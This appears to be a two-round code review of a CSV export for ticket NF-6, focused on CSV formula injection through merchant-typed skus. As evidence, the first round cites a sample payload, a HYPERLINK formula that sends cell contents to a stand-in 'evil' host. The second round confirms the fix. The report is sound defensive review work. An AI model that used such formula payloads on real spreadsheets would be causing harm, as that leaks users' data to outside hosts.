## Verdict
Not valid, 1 blocking finding: a merchant-typed sku starting with `=`, `+`, `-` or `@` is exported as a live spreadsheet formula.

## Blocking
B1. Neutralize spreadsheet formulas in exported text fields.
- Blocks because: the ticket says "Skus are free text typed by merchants" and "Finance opens the file with a spreadsheet"; the invariant (input, written from the triggers) is that a sku is data in the cell and never executes in finance's spreadsheet. A formula crosses a trust boundary to a dangerous operation (data sent to a URL, DDE).
- Evidence: at eddc029, `export_csv` of a cart with sku `=HYPERLINK("http://evil/?"&A1,"x")` gives the line `"=HYPERLINK(""http://evil/?""&A1,""x"")",100,1,100`; the cell starts with `=`. Skus `+1`, `-2`, `@SUM(1)` and `\tx` are exported raw (`+1,100,1,100`, ...).
- Actor: a merchant (or anyone who can set a sku) types the sku in the catalog; finance opens the export in a spreadsheet.
- Expected: every exported text field whose first character is `=`, `+`, `-`, `@`, tab or carriage return is prefixed so that the spreadsheet reads it as text (e.g. a leading `'`), and RFC 4180 quoting still applies on top.
- Proof of done: one test per leading character (`=`, `+`, `-`, `@`, tab, `\r`) asserting that the exported sku cell does not start with it; the existing acceptance tests stay unchanged (plain skus, `x,y`, `say "hi"` are unaffected).
- Non-goals: numeric columns (they come from validated integers; negative prices are refused by `Cart.add`); a UTF-8 BOM for accents (the ticket fixes the output as UTF-8 text, a product choice for the owner).

## Acceptance
- Two lines exact output: `test_two_lines` compares the exact string; fails if the format changes.
- Sku `x,y` and `say "hi"`: `test_quoting` asserts both exact lines; can fail.
- Empty cart: `test_empty` asserts the header only; can fail.
- `./scripts/check`: ran at eddc029, 8 tests OK.

## Invariant attacked
A free-text sku never becomes executable content in the spreadsheet that opens the file.

## Attempts
- Formula skus (`=HYPERLINK(...)`, `+1`, `-2`, `@SUM(1)`, tab): all exported unneutralized. Defect (B1).
- Comma, quote, `\n`, `\r`, accents: quoted and doubled per RFC 4180, UTF-8 kept. Held.
- Other paths: `export_csv` is the only public function; the cart rejects non-positive qty and negative price. Nothing else reaches the file.

## History and scope
One commit with tests and code together (no test-first order, not a fix, so no before-the-fix run). No test was changed. Files are `shop/export.py` and `tests/test_export.py`: within scope.

## Non-blocking
- `test_quoting` has no `\r` or leading-`=` case.
- Empty-cart and ordering behaviour rely on `Cart.to_dict` insertion order; fine today.

## Details

- Ticket: NF-6
- Verdict: not valid
- Triggers: input
- Round: 1
- Commit: eddc029826f97405fce2753f4937c5461a416b27

## Round 2

Verdict: valid, 0 blocking findings.

- B1: fixed. At 34f8d57 (clean export, 15 tests OK) the skus `=1+1`, `+1`, `-2`, `@S`, `\tx`, `\rx` export as `'=1+1`, `'+1`, `'-2`, `'@S`, `'\tx`, `"'\rx"`; `=a,b` as `"'=a,b"` (quoting applies on top); `a=b`, ` =1`, `ok`, `x,y` are unchanged. The 7 new formula tests run against eddc029 code fail (7 failures), and pass at 34f8d57.

Fix diff (eddc029..34f8d57): one tuple `FORMULA_LEADS` and a 2-line prefix in `_field` (shop/export.py), and 40 added test lines (`FormulaTest`: one test per leading character, one exact-line test). No existing test or assertion was changed or weakened; the acceptance tests are untouched. Tests came in commit 8e3b930 before the fix 34f8d57. Scope: only `shop/export.py` and `tests/test_export.py`.

### Blocking
None.

### Non-blocking
- `Cart.from_dict` skips the price check, so a restored cart can hold a negative price, exported as a plain `-5` number cell; a numeric column, outside the class of B1.
- The per-character tests check the cell start only; the exact-line test covers one case (`=`) for quoting.

### Details

- Ticket: NF-6
- Verdict: valid
- Triggers: input
- Round: 2
- Commit: 34f8d57
